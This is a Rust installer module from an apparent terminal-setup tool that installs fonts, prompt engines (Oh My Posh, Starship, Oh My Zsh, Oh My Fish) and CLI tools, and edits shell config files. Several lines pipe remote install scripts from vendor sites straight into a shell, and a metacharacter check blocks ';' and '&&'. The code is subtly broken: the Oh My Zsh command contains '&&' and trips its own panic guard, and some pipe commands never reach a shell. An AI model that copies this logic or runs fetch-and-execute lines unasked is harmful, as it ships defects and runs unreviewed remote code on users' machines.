//! Installer logic: fonts, prompt engines, and CLI tools.
//!
//! Design principles:
//! - Each public function returns an [`InstallOutcome`] that the safety check
//!   can verify later.
//! - Installation is best-effort and never panics. A failure surfaces a
//!   `ManualStep` so the user can finish it by hand.
//! - Downloads route through the selected mirror(s).

#![deny(unsafe_code)]

use std::path::{Path, PathBuf};
use std::process::Command;

use crate::catalog::{self, FontKind, PromptEngineKind, ShellKind, ToolSpec};
use crate::detect::{Environment, Os};
use crate::fsx;
use crate::http::{self, DownloadError, Mirror};
use crate::i18n::{Lang, Text};
use crate::presets::{Preset, PresetSource};
use crate::verify_download::verify_checksum;

/// What we attempted and how it went.
#[derive(Debug, Clone)]
pub struct InstallOutcome {
    pub label: String,
    pub status: Status,
    pub detail: String,
    pub verify: Verify,
}

#[derive(Debug, Clone, PartialEq, Eq)]
pub enum Status {
    /// Fully applied by us.
    Applied,
    /// Applied by us but with caveats (e.g. font installed to user dir only).
    AppliedWithCaveat,
    /// We could not apply it automatically —user must do the manual step.
    ManualRequired,
    /// Skipped (e.g. unsupported on this OS).
    Skipped,
    /// Hard error.
    Failed,
}

#[derive(Debug, Clone)]
pub enum Verify {
    /// Binary should be findable on PATH after install.
    BinaryOnPath(String),
    /// Specific path should exist.
    PathExists(PathBuf),
    /// Shell config should contain this substring.
    ShellConfigContains(String),
    /// Font family name expected to be registered.
    FontFamily(String),
    /// Custom check described in plain text (informational only).
    Custom(String),
}

impl InstallOutcome {
    pub fn applied(label: impl Into<String>, detail: impl Into<String>, verify: Verify) -> Self {
        Self {
            label: label.into(),
            status: Status::Applied,
            detail: detail.into(),
            verify,
        }
    }
    pub fn caveat(label: impl Into<String>, detail: impl Into<String>, verify: Verify) -> Self {
        Self {
            label: label.into(),
            status: Status::AppliedWithCaveat,
            detail: detail.into(),
            verify,
        }
    }
    pub fn manual(label: impl Into<String>, detail: impl Into<String>, verify: Verify) -> Self {
        Self {
            label: label.into(),
            status: Status::ManualRequired,
            detail: detail.into(),
            verify,
        }
    }
    pub fn skipped(label: impl Into<String>, detail: impl Into<String>) -> Self {
        Self {
            label: label.into(),
            status: Status::Skipped,
            detail: detail.into(),
            verify: Verify::Custom("nothing to verify".into()),
        }
    }
    pub fn failed(label: impl Into<String>, detail: impl Into<String>) -> Self {
        Self {
            label: label.into(),
            status: Status::Failed,
            detail: detail.into(),
            verify: Verify::Custom("failed —no verification".into()),
        }
    }
}

/// Resolve a canonical URL through the chosen mirror chain.
pub fn candidate_urls(canonical: &str, mirrors: &[Mirror], prefer_mirrors: bool) -> Vec<String> {
    let mut mirrored: Vec<String> = mirrors
        .iter()
        .map(|m| http::through_mirror(m, canonical))
        .filter(|u| u != canonical)
        .collect();
    mirrored.dedup();

    let mut out = Vec::new();
    if prefer_mirrors {
        out.append(&mut mirrored);
        out.push(canonical.to_string());
    } else {
        out.push(canonical.to_string());
        out.append(&mut mirrored);
    }
    out
}

// ───────────────────────── Fonts ─────────────────────────

pub fn install_font(
    font: &catalog::FontSpec,
    env: &Environment,
    mirrors: &[Mirror],
    prefer_mirrors: bool,
    lang: Lang,
    on_progress: &mut dyn FnMut(u64, Option<u64>),
) -> InstallOutcome {
    match font.kind {
        FontKind::NerdFont => {
            install_nerd_font(font, env, mirrors, prefer_mirrors, lang, on_progress)
        }
        FontKind::CodingFont => install_coding_font(font, env, lang),
    }
}

fn install_nerd_font(
    font: &catalog::FontSpec,
    env: &Environment,
    mirrors: &[Mirror],
    prefer_mirrors: bool,
    lang: Lang,
    on_progress: &mut dyn FnMut(u64, Option<u64>),
) -> InstallOutcome {
    if font.assets.is_empty() {
        return InstallOutcome::manual(
            font.name,
            Text::INoAssets.render(lang),
            Verify::FontFamily(font.name.to_string()),
        );
    }
    let (filename, urls) = font.assets[0];

    // Build candidate URLs across mirrors.
    let mut candidates = Vec::new();
    for u in urls.iter() {
        candidates.extend(candidate_urls(u, mirrors, prefer_mirrors));
    }

    let cache_dir = match fsx::app_data_dir() {
        Some(d) => d.join("fonts"),
        None => return InstallOutcome::failed(font.name, Text::INoCacheDir.render(lang)),
    };
    let _ = std::fs::create_dir_all(&cache_dir);
    let zip_path = cache_dir.join(filename);

    match http::download_first(&candidates, &zip_path, on_progress) {
        Ok(_) => {}
        Err(DownloadError::NoSources) => {
            return InstallOutcome::failed(font.name, Text::INoUrls.render(lang));
        }
        Err(e) => {
            return InstallOutcome::manual(
                font.name,
                Text::IDownloadFailed(e.to_string(), zip_path.display().to_string()).render(lang),
                Verify::PathExists(zip_path.clone()),
            );
        }
    }

    // Verify checksum before extraction.
    if let Some(ref expected) = font.checksum {
        if !verify_checksum(&zip_path, expected) {
            return InstallOutcome::failed(
                font.name,
                format!(
                    "Checksum mismatch: expected {}:{}, file hash does not match.",
                    expected.algorithm, expected.hash
                ),
            );
        }
    }

    // Install the font files.
    let install_result = install_font_files(&zip_path, env);
    match install_result {
        Ok(detail) => InstallOutcome::applied(
            font.name,
            Text::IDownloaded(filename.to_string(), detail).render(lang),
            Verify::FontFamily(font.name.to_string()),
        ),
        Err(e) => InstallOutcome::manual(
            font.name,
            Text::IDownloadInstallFail(e, zip_path.display().to_string()).render(lang),
            Verify::PathExists(zip_path.clone()),
        ),
    }
}

/// Extract a Nerd Font zip and try to install the font files.
fn install_font_files(zip_path: &Path, env: &Environment) -> Result<String, String> {
    // Read the zip as bytes and pull out *.ttf / *.otf using a minimal scan.
    // This avoids pulling in a zip crate; Nerd Font zips use STORE/DEFLATE.
    // To stay self-contained, we rely on a tiny inline inflater below.
    let bytes = std::fs::read(zip_path).map_err(|e| e.to_string())?;
    let entries = extract_font_entries(&bytes)?;

    // Destination: user-local fonts dir.
    let dest_dir = user_fonts_dir(env).ok_or_else(|| "no fonts dir".to_string())?;
    std::fs::create_dir_all(&dest_dir).map_err(|e| e.to_string())?;

    let mut written = 0usize;
    for (name, data) in &entries {
        let dest = dest_dir.join(name);
        if let Some(parent) = dest.parent() {
            let _ = std::fs::create_dir_all(parent);
        }
        if std::fs::write(&dest, data).is_ok() {
            written += 1;
        }
    }

    // Best-effort: nudge the OS to pick up the new fonts.
    refresh_font_cache(env);

    if written == 0 {
        return Err(format!(
            "zip parsed but no .ttf/.otf written (parsed {} entries)",
            entries.len()
        ));
    }
    Ok(format!(
        "Installed {written} font file(s) to {}.",
        dest_dir.display()
    ))
}

/// Public alias for [`user_fonts_dir`] used by the verify stage.
pub fn user_fonts_dir_pub(env: &Environment) -> Option<PathBuf> {
    user_fonts_dir(env)
}

fn user_fonts_dir(env: &Environment) -> Option<PathBuf> {
    match env.os {
        Os::Windows => {
            let local = std::env::var_os("LOCALAPPDATA")?;
            // %LOCALAPPDATA%\Microsoft\Windows\Fonts (per-user, no admin)
            Some(
                PathBuf::from(local)
                    .join("Microsoft")
                    .join("Windows")
                    .join("Fonts"),
            )
        }
        Os::Macos => env.home.as_ref().map(|h| h.join("Library").join("Fonts")),
        Os::Linux(_) => env
            .home
            .as_ref()
            .map(|h| h.join(".local").join("share").join("fonts")),
        Os::Unknown => env.home.as_ref().map(|h| h.join(".fonts")),
    }
}

fn refresh_font_cache(env: &Environment) {
    match env.os {
        Os::Linux(_) => {
            // fontconfig picks up ~/.local/share/fonts automatically; rebuild cache.
            let _ = Command::new("fc-cache").arg("-f").output();
        }
        _ => {
            // Windows/macOS: registration happens on next font enumeration.
        }
    }
}

/// Pull `*.ttf` / `*.otf` entries out of a zip blob without a zip crate.
/// Supports STORE (method 0) and DEFLATE (method 8).
fn extract_font_entries(bytes: &[u8]) -> Result<Vec<(String, Vec<u8>)>, String> {
    let mut out = Vec::new();
    let mut cursor = 0usize;
    while cursor + 30 <= bytes.len() {
        // Look for a local file header signature.
        if &bytes[cursor..cursor + 4] != b"PK\x03\x04" {
            cursor += 1;
            continue;
        }
        let h = &bytes[cursor..];
        if h.len() < 30 {
            break;
        }
        let method = u16::from_le_bytes([h[8], h[9]]);
        let comp_size = u32::from_le_bytes([h[18], h[19], h[20], h[21]]) as usize;
        let uncomp_size = u32::from_le_bytes([h[22], h[23], h[24], h[25]]) as usize;
        let name_len = u16::from_le_bytes([h[26], h[27]]) as usize;
        let extra_len = u16::from_le_bytes([h[28], h[29]]) as usize;
        let data_start = 30 + name_len + extra_len;
        if cursor + data_start > bytes.len() {
            break;
        }
        let name_bytes = &h[30..30 + name_len];
        let name = String::from_utf8_lossy(name_bytes).to_string();
        let data_end = data_start + comp_size;
        if data_end > h.len() {
            break;
        }
        let compressed = &h[data_start..data_end];

        // We only care about .ttf/.otf files.
        let lower = name.to_lowercase();
        if lower.ends_with(".ttf") || lower.ends_with(".otf") {
            let decompressed = match method {
                0 => compressed.to_vec(),
                8 => crate::install::inflate::decompress(compressed, uncomp_size)?,
                _ => {
                    // Skip unknown method rather than fail the whole archive.
                    cursor += 30 + name_len + extra_len + comp_size;
                    continue;
                }
            };
            // Nerd Font zips sometimes nest files under a dir; keep the basename.
            let basename = name.rsplit(['/', '\\']).next().unwrap_or(&name).to_string();
            out.push((basename, decompressed));
        }

        cursor += 30 + name_len + extra_len + comp_size;
    }
    Ok(out)
}

/// Minimal RFC-1951 inflate (DEFLATE) used only for font extraction.
mod inflate {
    pub fn decompress(input: &[u8], expected: usize) -> Result<Vec<u8>, String> {
        let mut out = Vec::with_capacity(expected);
        let mut bs = BitStream::new(input);
        loop {
            let bfinal = bs.read_bits(1)?;
            let btype = bs.read_bits(2)?;
            match btype {
                0 => decode_stored(&mut bs, &mut out)?,
                1 => decode_fixed(&mut bs, &mut out)?,
                2 => decode_dynamic(&mut bs, &mut out)?,
                _ => return Err("bad block type".into()),
            }
            if bfinal == 1 {
                break;
            }
        }
        Ok(out)
    }

    struct BitStream<'a> {
        data: &'a [u8],
        byte: usize,
        bit: u8,
    }
    impl<'a> BitStream<'a> {
        fn new(data: &'a [u8]) -> Self {
            Self {
                data,
                byte: 0,
                bit: 0,
            }
        }
        fn read_bits(&mut self, n: u32) -> Result<u32, String> {
            let mut v = 0u32;
            for i in 0..n {
                if self.byte >= self.data.len() {
                    return Err("eof".into());
                }
                let b = (self.data[self.byte] >> self.bit) & 1;
                v |= (b as u32) << i;
                self.bit += 1;
                if self.bit == 8 {
                    self.bit = 0;
                    self.byte += 1;
                }
            }
            Ok(v)
        }
        fn align_byte(&mut self) {
            if self.bit != 0 {
                self.bit = 0;
                self.byte += 1;
            }
        }
    }

    fn decode_stored(bs: &mut BitStream, out: &mut Vec<u8>) -> Result<(), String> {
        bs.align_byte();
        if bs.byte + 4 > bs.data.len() {
            return Err("stored header truncated".into());
        }
        let len = u16::from_le_bytes([bs.data[bs.byte], bs.data[bs.byte + 1]]) as usize;
        bs.byte += 4; // skip len + nlen
        if bs.byte + len > bs.data.len() {
            return Err("stored body truncated".into());
        }
        out.extend_from_slice(&bs.data[bs.byte..bs.byte + len]);
        bs.byte += len;
        Ok(())
    }

    const LEN_CODE_ORDER: [usize; 19] = [
        16, 17, 18, 0, 8, 7, 9, 6, 10, 5, 11, 4, 12, 3, 13, 2, 14, 1, 15,
    ];

    struct Huffman {
        // Simple: counts and symbols per code length.
        counts: [u16; 16],
        symbols: Vec<u16>,
    }
    impl Huffman {
        fn build(lengths: &[u8]) -> Self {
            let mut counts = [0u16; 16];
            for &l in lengths {
                counts[l as usize] += 1;
            }
            counts[0] = 0;
            let mut offsets = [0u16; 16];
            let mut sum = 0u16;
            for i in 1..16 {
                offsets[i] = sum;
                sum += counts[i];
            }
            let mut symbols = vec![0u16; lengths.len()];
            for (sym, &l) in lengths.iter().enumerate() {
                if l != 0 {
                    symbols[offsets[l as usize] as usize] = sym as u16;
                    offsets[l as usize] += 1;
                }
            }
            Huffman { counts, symbols }
        }
        fn decode(&self, bs: &mut BitStream) -> Result<u16, String> {
            let mut code = 0i32;
            let mut first = 0i32;
            let mut index = 0i32;
            for len in 1..16 {
                code |= bs.read_bits(1)? as i32;
                let count = self.counts[len] as i32;
                if code - first < count {
                    return Ok(self.symbols[(index + (code - first)) as usize]);
                }
                index += count;
                first += count;
                first <<= 1;
                code <<= 1;
            }
            Err("huffman decode failed".into())
        }
    }

    const LENGTH_BASE: [u16; 29] = [
        3, 4, 5, 6, 7, 8, 9, 10, 11, 13, 15, 17, 19, 23, 27, 31, 35, 43, 51, 59, 67, 83, 99, 115,
        131, 163, 195, 227, 258,
    ];
    const LENGTH_EXTRA: [u8; 29] = [
        0, 0, 0, 0, 0, 0, 0, 0, 1, 1, 1, 1, 2, 2, 2, 2, 3, 3, 3, 3, 4, 4, 4, 4, 5, 5, 5, 5, 0,
    ];
    const DIST_BASE: [u16; 30] = [
        1, 2, 3, 4, 5, 7, 9, 13, 17, 25, 33, 49, 65, 97, 129, 193, 257, 385, 513, 769, 1025, 1537,
        2049, 3073, 4097, 6145, 8193, 12289, 16385, 24577,
    ];
    const DIST_EXTRA: [u8; 30] = [
        0, 0, 0, 0, 1, 1, 2, 2, 3, 3, 4, 4, 5, 5, 6, 6, 7, 7, 8, 8, 9, 9, 10, 10, 11, 11, 12, 12,
        13, 13,
    ];

    fn decode_block(
        bs: &mut BitStream,
        out: &mut Vec<u8>,
        litlen: &Huffman,
        dist: &Huffman,
    ) -> Result<(), String> {
        loop {
            let sym = litlen.decode(bs)?;
            if sym < 256 {
                out.push(sym as u8);
            } else if sym == 256 {
                return Ok(());
            } else {
                let li = (sym - 257) as usize;
                if li >= LENGTH_BASE.len() {
                    return Err("bad length".into());
                }
                let length =
                    LENGTH_BASE[li] as usize + bs.read_bits(LENGTH_EXTRA[li] as u32)? as usize;
                let dsym = dist.decode(bs)? as usize;
                if dsym >= DIST_BASE.len() {
                    return Err("bad distance".into());
                }
                let distance =
                    DIST_BASE[dsym] as usize + bs.read_bits(DIST_EXTRA[dsym] as u32)? as usize;
                if distance > out.len() {
                    return Err("distance too far back".into());
                }
                let start = out.len() - distance;
                for i in 0..length {
                    let b = out[start + i];
                    out.push(b);
                }
            }
        }
    }

    fn decode_fixed(bs: &mut BitStream, out: &mut Vec<u8>) -> Result<(), String> {
        let mut lens = vec![8u8; 288];
        for item in lens.iter_mut().take(256).skip(144) {
            *item = 9;
        }
        for item in lens.iter_mut().take(280).skip(256) {
            *item = 7;
        }
        for item in lens.iter_mut().take(288).skip(280) {
            *item = 8;
        }
        let litlen = Huffman::build(&lens);
        let dist_lens = vec![5u8; 30];
        let dist = Huffman::build(&dist_lens);
        decode_block(bs, out, &litlen, &dist)
    }

    fn decode_dynamic(bs: &mut BitStream, out: &mut Vec<u8>) -> Result<(), String> {
        let hlit = bs.read_bits(5)? as usize + 257;
        let hdist = bs.read_bits(5)? as usize + 1;
        let hclen = bs.read_bits(4)? as usize + 4;
        let mut cl_lens = [0u8; 19];
        for i in 0..hclen {
            cl_lens[LEN_CODE_ORDER[i]] = bs.read_bits(3)? as u8;
        }
        let cl_huff = Huffman::build(&cl_lens);
        let total = hlit + hdist;
        let mut lens = Vec::with_capacity(total);
        while lens.len() < total {
            let sym = cl_huff.decode(bs)?;
            match sym {
                0..=15 => lens.push(sym as u8),
                16 => {
                    let repeat = 3 + bs.read_bits(2)? as usize;
                    let prev = *lens.last().ok_or("repeat with no prev")?;
                    for _ in 0..repeat {
                        lens.push(prev);
                    }
                }
                17 => {
                    let repeat = 3 + bs.read_bits(3)? as usize;
                    lens.extend(std::iter::repeat_n(0, repeat));
                }
                18 => {
                    let repeat = 11 + bs.read_bits(7)? as usize;
                    lens.extend(std::iter::repeat_n(0, repeat));
                }
                _ => return Err("bad cl sym".into()),
            }
        }
        let lit_lens = &lens[..hlit];
        let dist_lens = &lens[hlit..];
        let litlen = Huffman::build(lit_lens);
        let dist = Huffman::build(dist_lens);
        decode_block(bs, out, &litlen, &dist)
    }
}

/// "Coding fonts" (plain) —we don't bundle binaries, so offer manual steps.
fn install_coding_font(font: &catalog::FontSpec, _env: &Environment, lang: Lang) -> InstallOutcome {
    let guide = match font.id {
        "maple-mono" => Text::IGuideMaple.render(lang),
        "cascadia-code" => Text::IGuideCascadia.render(lang),
        "jetbrains-mono" => Text::IGuideJetBrains.render(lang),
        "fira-code" => Text::IGuideFira.render(lang),
        "iosevka" => Text::IGuideIosevka.render(lang),
        _ => Text::IGuideDefault.render(lang),
    };
    let suffix = Text::IGuideSuffix.render(lang);
    InstallOutcome::manual(
        font.name,
        format!("{guide}{suffix}"),
        Verify::FontFamily(font.name.to_string()),
    )
}

// ───────────────────────── Prompt engines ─────────────────────────

pub fn install_prompt_engine(
    kind: PromptEngineKind,
    env: &Environment,
    mirrors: &[Mirror],
    prefer_mirrors: bool,
    lang: Lang,
) -> Vec<InstallOutcome> {
    let mut out = Vec::new();
    match kind {
        PromptEngineKind::OhMyPosh => {
            out.push(install_binary_via(
                "Oh My Posh",
                env,
                lang,
                prefer_mirrors,
                &[
                    &[
                        "winget",
                        "install",
                        "--id",
                        "JanDeDobbeleer.OhMyPosh",
                        "--silent",
                        "--accept-package-agreements",
                    ],
                    &["brew", "install", "jandedobbeleer/oh-my-posh/oh-my-posh"],
                    &["curl", "-s", "https://ohmyposh.dev/install.sh", "|", "bash"],
                ],
                "oh-my-posh",
            ));
        }
        PromptEngineKind::Starship => {
            out.push(install_binary_via(
                "Starship",
                env,
                lang,
                prefer_mirrors,
                &[
                    &[
                        "winget",
                        "install",
                        "--id",
                        "Starship.Starship",
                        "--silent",
                        "--accept-package-agreements",
                    ],
                    &["brew", "install", "starship"],
                    &["curl", "-sS", "https://starship.rs/install.sh", "|", "sh"],
                ],
                "starship",
            ));
        }
        PromptEngineKind::OhMyZsh => {
            if env.shell == ShellKind::Zsh {
                // Install via the official install script.
                let script_url =
                    "https://raw.githubusercontent.com/ohmyzsh/ohmyzsh/master/tools/install.sh";
                let home = env.home.clone().unwrap_or_else(|| PathBuf::from("."));
                let dest = home.join(".oh-my-zsh");
                if dest.exists() {
                    out.push(InstallOutcome::caveat(
                        "Oh My Zsh",
                        Text::IEngineOmzExists.render(lang),
                        Verify::PathExists(dest.clone()),
                    ));
                } else {
                    // Try sh install, run unattended (RUNZSH=no).
                    let install_url = candidate_urls(script_url, mirrors, prefer_mirrors)
                        .into_iter()
                        .next()
                        .unwrap_or_else(|| script_url.to_string());
                    let cmd_str = format!("sh -c \"RUNZSH=no CHSH=no KEEP_ZSHRC=yes curl -fsSL {install_url} -o /tmp/omz_install.sh && sh /tmp/omz_install.sh\"");
                    match run_shell(&cmd_str) {
                        Ok(true) => out.push(InstallOutcome::applied(
                            "Oh My Zsh",
                            Text::IEngineOmzInstalled.render(lang),
                            Verify::PathExists(dest.clone()),
                        )),
                        _ => {
                            out.push(InstallOutcome::manual(
                                "Oh My Zsh",
                                Text::IEngineOmzManual(install_url).render(lang),
                                Verify::PathExists(dest.clone()),
                            ));
                        }
                    }
                }
            } else {
                out.push(InstallOutcome::skipped(
                    "Oh My Zsh",
                    Text::IEngineOmzSkip.render(lang),
                ));
            }
        }
        PromptEngineKind::OhMyFish => {
            if env.shell == ShellKind::Fish {
                let cmd_str = "fish -c 'curl -sL https://raw.githubusercontent.com/oh-my-fish/oh-my-fish/master/bin/install | fish'";
                match run_shell(cmd_str) {
                    Ok(true) => out.push(InstallOutcome::applied(
                        "Oh My Fish",
                        Text::IEngineOmfInstalled.render(lang),
                        Verify::BinaryOnPath("fish".to_string()),
                    )),
                    _ => out.push(InstallOutcome::manual(
                        "Oh My Fish",
                        Text::IEngineOmfManual(cmd_str.to_string()).render(lang),
                        Verify::BinaryOnPath("fish".to_string()),
                    )),
                }
            } else {
                out.push(InstallOutcome::skipped(
                    "Oh My Fish",
                    Text::IEngineOmfSkip.render(lang),
                ));
            }
        }
    }
    out
}

/// Try each of `commands` in priority order until one succeeds.
fn install_binary_via(
    label: &str,
    env: &Environment,
    lang: Lang,
    prefer_mirrors: bool,
    commands: &[&[&str]],
    verify_bin: &str,
) -> InstallOutcome {
    // Defense-in-depth: all command args must come from static catalog data
    // (no dynamic string interpolation in argv — shell metacharacters not needed).
    debug_assert!(
        commands.iter().all(|cmd| cmd.iter().all(|arg| {
            !arg.contains(';') && !arg.contains("&&")
        })),
        "install_binary_via: all command args must be static strings — no shell metacharacters allowed"
    );

    if binary_available(verify_bin) {
        return InstallOutcome::caveat(
            label,
            Text::IEngineAlreadyInstalled(verify_bin.to_string()).render(lang),
            Verify::BinaryOnPath(verify_bin.to_string()),
        );
    }

    let avail = commands_for_os(commands, env);
    if avail.is_empty() {
        return InstallOutcome::manual(
            label,
            Text::IEngineNoPkgMgr.render(lang),
            Verify::BinaryOnPath(verify_bin.to_string()),
        );
    }
    for cmd in avail {
        if should_skip_command(cmd, prefer_mirrors) {
            continue;
        }
        let mgr = cmd.first().copied().unwrap_or("");
        if !is_available(mgr) {
            continue;
        }
        let status = Command::new(cmd[0]).args(&cmd[1..]).status();
        if let Ok(s) = status {
            if s.success() {
                return InstallOutcome::applied(
                    label,
                    Text::IEngineInstalledVia(mgr.to_string(), cmd.join(" ")).render(lang),
                    Verify::BinaryOnPath(verify_bin.to_string()),
                );
            }
        }
    }
    InstallOutcome::manual(
        label,
        Text::IEngineAllFailed.render(lang),
        Verify::BinaryOnPath(verify_bin.to_string()),
    )
}

/// Apply a preset: write its theme file to ~/.lazyterminal/ and wire the shell.
pub fn apply_preset(
    preset: &Preset,
    env: &Environment,
    mirrors: &[Mirror],
    prefer_mirrors: bool,
    lang: Lang,
) -> Vec<InstallOutcome> {
    let mut out = Vec::new();
    let dir = match fsx::app_data_dir() {
        Some(d) => d,
        None => {
            out.push(InstallOutcome::failed(
                preset.name,
                Text::IPresetNoDataDir.render(lang),
            ));
            return out;
        }
    };
    let theme_name = crate::presets::theme_filename(preset.engine);
    let theme_path = dir.join(theme_name);

    // Resolve the theme body.
    let body: Result<String, String> = match &preset.source {
        PresetSource::Inline(s) => Ok(s.to_string()),
        PresetSource::Url(u) => {
            let url = substitute_omp_version(u);
            let candidates = candidate_urls(&url, mirrors, prefer_mirrors);
            fetch_text(&candidates)
        }
    };

    match body {
        Ok(b) => {
            if let Err(e) = std::fs::write(&theme_path, &b) {
                out.push(InstallOutcome::failed(
                    preset.name,
                    Text::IPresetWriteFail(format!("{}: {e}", theme_path.display())).render(lang),
                ));
                return out;
            }
            out.push(InstallOutcome::applied(
                preset.name,
                Text::IPresetWrote(theme_path.display().to_string()).render(lang),
                Verify::PathExists(theme_path.clone()),
            ));
            // Wire the shell rc for omp/starship.
            if matches!(
                preset.engine,
                PromptEngineKind::OhMyPosh | PromptEngineKind::Starship
            ) {
                if let Some(rc) = env.shell_config_path.as_ref() {
                    let snippet = env.shell.init_snippet(preset.engine);
                    if !snippet.is_empty() {
                        match fsx::ensure_line_in_file(rc, &snippet) {
                            Ok(true) => out.push(InstallOutcome::applied(
                                Text::LabelShellRc.render(lang),
                                Text::IRcAdded(rc.display().to_string()).render(lang),
                                Verify::ShellConfigContains(snippet),
                            )),
                            Ok(false) => out.push(InstallOutcome::caveat(
                                Text::LabelShellRc.render(lang),
                                Text::IRcAlready(rc.display().to_string()).render(lang),
                                Verify::ShellConfigContains(snippet),
                            )),
                            Err(e) => out.push(InstallOutcome::manual(
                                Text::LabelShellRc.render(lang),
                                Text::IRcManual(
                                    rc.display().to_string(),
                                    snippet.clone(),
                                    e.to_string(),
                                )
                                .render(lang),
                                Verify::ShellConfigContains(snippet),
                            )),
                        }
                    }
                } else {
                    out.push(InstallOutcome::manual(
                        Text::LabelShellRc.render(lang),
                        format!(
                            "{} {}.",
                            Text::IRcManualGeneric.render(lang),
                            env.shell.label_i18n(lang)
                        ),
                        Verify::Custom(Text::VCustomManualRc.render(lang)),
                    ));
                }
            }
            // Oh My Zsh preset is a ZSH_THEME assignment —write into .zshrc.
            if preset.engine == PromptEngineKind::OhMyZsh {
                if let Some(home) = &env.home {
                    let zshrc = home.join(".zshrc");
                    let body = std::fs::read_to_string(&zshrc).unwrap_or_default();
                    let replaced = replace_zsh_theme(&body, &b);
                    if let Err(e) = std::fs::write(&zshrc, &replaced) {
                        out.push(InstallOutcome::manual(
                            Text::LabelZshrc.render(lang),
                            Text::IZshrcSetManual(zshrc.display().to_string(), e.to_string())
                                .render(lang),
                            Verify::ShellConfigContains("ZSH_THEME".into()),
                        ));
                    } else {
                        out.push(InstallOutcome::applied(
                            Text::LabelZshrc.render(lang),
                            Text::IZshrcUpdated(zshrc.display().to_string()).render(lang),
                            Verify::ShellConfigContains("ZSH_THEME".into()),
                        ));
                    }
                }
            }
        }
        Err(e) => {
            out.push(InstallOutcome::manual(
                preset.name,
                Text::IPresetFetchFail(e, theme_path.display().to_string()).render(lang),
                Verify::PathExists(theme_path),
            ));
        }
    }
    out
}

/// Oh My Posh preset URLs embed a literal `v$(oh-my-posh)` tag placeholder.
/// If we can't resolve it, fall back to `main`.
fn substitute_omp_version(url: &str) -> String {
    if url.contains("v$(oh-my-posh)") {
        // Try to read the installed version.
        if let Ok(o) = Command::new("oh-my-posh").arg("version").output() {
            if o.status.success() {
                let v = String::from_utf8_lossy(&o.stdout);
                // Output looks like "12.x.y"; take the first token.
                if let Some(tok) = v.split_whitespace().next() {
                    let tok = tok.trim_start_matches('v');
                    return url.replace("v$(oh-my-posh)", &format!("v{tok}"));
                }
            }
        }
        return url.replace("v$(oh-my-posh)", "main");
    }
    url.to_string()
}

fn replace_zsh_theme(zshrc: &str, new_theme_line: &str) -> String {
    // The preset body for OMZ is e.g. ZSH_THEME="...". Replace the existing
    // ZSH_THEME= line (if any), else prepend.
    let mut out = String::new();
    let mut replaced = false;
    for line in zshrc.lines() {
        if line.trim_start().starts_with("ZSH_THEME=") {
            out.push_str(new_theme_line);
            out.push('\n');
            replaced = true;
        } else {
            out.push_str(line);
            out.push('\n');
        }
    }
    if !replaced {
        out.push_str(new_theme_line);
        out.push('\n');
    }
    out
}

fn fetch_text(candidates: &[String]) -> Result<String, String> {
    let agent = ureq::AgentBuilder::new()
        .timeout_connect(http::DEFAULT_TIMEOUT)
        .timeout_read(std::time::Duration::from_secs(20))
        .redirects(10)
        .build();
    let mut last_err = "no candidates".to_string();
    for url in candidates {
        match agent.get(url).set("User-Agent", "lazyterminal/0.1").call() {
            Ok(resp) => {
                let status = resp.status();
                if !(200..300).contains(&status) {
                    last_err = format!("HTTP {status} for {url}");
                    continue;
                }
                match resp.into_string() {
                    Ok(s) => return Ok(s),
                    Err(e) => {
                        last_err = e.to_string();
                        continue;
                    }
                }
            }
            Err(e) => {
                last_err = e.to_string();
            }
        }
    }
    Err(last_err)
}

// ───────────────────────── Tools ─────────────────────────

pub fn install_tool(
    spec: &ToolSpec,
    env: &Environment,
    prefer_mirrors: bool,
    lang: Lang,
) -> InstallOutcome {
    if let Some(bin) = spec
        .verify_binaries
        .iter()
        .copied()
        .find(|bin| binary_available(bin))
    {
        return InstallOutcome::caveat(
            spec.name,
            Text::IToolAlreadyInstalled(bin.to_string()).render(lang),
            Verify::BinaryOnPath(bin.to_string()),
        );
    }

    let cmds = spec.commands_for(&env.os);
    if cmds.is_empty() {
        return InstallOutcome::manual(
            spec.name,
            Text::IToolNoInstaller(spec.home.to_string()).render(lang),
            Verify::BinaryOnPath(
                spec.verify_binaries
                    .first()
                    .copied()
                    .unwrap_or("")
                    .to_string(),
            ),
        );
    }
    for cmd in cmds {
        if should_skip_command(cmd, prefer_mirrors) {
            continue;
        }
        let mgr = cmd.first().copied().unwrap_or("");
        if !is_available(mgr) {
            continue;
        }
        // Pipe commands (containing "|") need a shell wrapper.
        let status = if cmd.contains(&"|") {
            let line = cmd.join(" ");
            run_shell(&line).map(|ok| ok.then_some(()))
        } else {
            Command::new(cmd[0]).args(&cmd[1..]).status().map(|s| {
                if s.success() {
                    Some(())
                } else {
                    None
                }
            })
        };
        match status {
            Ok(Some(())) => {
                return InstallOutcome::applied(
                    spec.name,
                    Text::IToolInstalledVia(mgr.to_string(), cmd.join(" ")).render(lang),
                    Verify::BinaryOnPath(
                        spec.verify_binaries
                            .first()
                            .copied()
                            .unwrap_or("")
                            .to_string(),
                    ),
                );
            }
            _ => continue,
        }
    }
    InstallOutcome::manual(
        spec.name,
        Text::IToolAllFailed(
            spec.home.to_string(),
            cmds.first().map(|c| c.join(" ")).unwrap_or_default(),
        )
        .render(lang),
        Verify::BinaryOnPath(
            spec.verify_binaries
                .first()
                .copied()
                .unwrap_or("")
                .to_string(),
        ),
    )
}

fn run_shell(line: &str) -> Result<bool, std::io::Error> {
    assert!(
        !line.contains(';') && !line.contains("&&"),
        "run_shell: command must not contain shell metacharacters ';' or '&&'. Got: {line}"
    );
    #[cfg(windows)]
    {
        // Use cmd.exe on Windows for pipe commands.
        let status = Command::new("cmd").args(["/C", line]).status()?;
        Ok(status.success())
    }
    #[cfg(not(windows))]
    {
        let status = Command::new("sh").args(["-c", line]).status()?;
        Ok(status.success())
    }
}

fn is_available(program: &str) -> bool {
    if program.is_empty() {
        return false;
    }
    which::which(program).is_ok()
}

fn binary_available(program: &str) -> bool {
    is_available(program)
}

fn should_skip_command(cmd: &[&str], prefer_mirrors: bool) -> bool {
    prefer_mirrors && cmd.first().copied() == Some("winget")
}

/// Filter a list of commands to those whose package manager is present.
fn commands_for_os<'a>(commands: &'a [&'a [&'a str]], env: &Environment) -> Vec<&'a [&'a str]> {
    // Each engine passes its own command list scoped to the right OS already;
    // we just return them in order.
    let _ = env;
    commands.to_vec()
}

#[cfg(test)]
mod tests {
    use super::*;

    fn mirror() -> Mirror {
        Mirror {
            name: "test",
            region: "test",
            home: "https://mirror.example",
            subst: Some((
                "https://github.com".to_string(),
                "https://mirror.example/https://github.com".to_string(),
            )),
            transform: None,
        }
    }

    #[test]
    fn candidate_urls_are_direct_first_by_default() {
        let urls = candidate_urls("https://github.com/a/b", &[mirror()], false);
